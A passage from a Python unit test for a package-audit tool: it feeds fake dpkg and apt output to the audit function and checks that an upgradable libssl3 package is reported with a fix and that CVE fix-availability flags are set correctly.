    assert diff.new_cves == []

    # Case 2: libssl3 IS listed in apt list --upgradable -> STILL marked fix_available=True & actionable even without /v1/vulns detail
    ex_upgradable = FakeExecutor(
        commands={
            "dpkg-query -W": CommandResult(
                "dpkg-query",
                0,
                (
                    "installed\tcurl\t8.5.0-2ubuntu10.17\n"
                    "installed\thplip\t3.23.12+dfsg0-0ubuntu5\n"
                    "installed\tlibssl3\t3.0.13-0ubuntu3.10\n"
                ),
                "",
            ),
            "apt list --upgradable": CommandResult(
                "apt",
                0,
                "Listing...\nlibssl3/noble-security 3.0.13-0ubuntu3.18 amd64 [upgradable from: 3.0.13-0ubuntu3.10]\n",
                "",
            ),
        }
    )
    stats2: dict[str, int] = {}
    findings2, vulns2, _ = collect_package_audit(
        ex_upgradable, os_info, include_cve_lookup=True, deep_scan=True, stats_out=stats2
    )
    by_id2 = {f.id: f for f in findings2}
    assert "pkg-cve-matches" in by_id2
    assert "libssl3" in by_id2["pkg-cve-matches"].remediation.commands[0]
    assert "hplip" not in by_id2["pkg-cve-matches"].remediation.commands[0]
    assert stats2["cves_fixable"] == 1
    assert stats2["cves_unfixed"] == 2
    by_cve2 = {v.cve_id: v for v in vulns2}
    assert by_cve2["UBUNTU-CVE-2026-0003"].fix_available is True
    assert by_cve2["UBUNTU-CVE-2026-0002"].fix_available is None
    assert by_cve2["UBUNTU-CVE-2026-0001"].fix_available is False
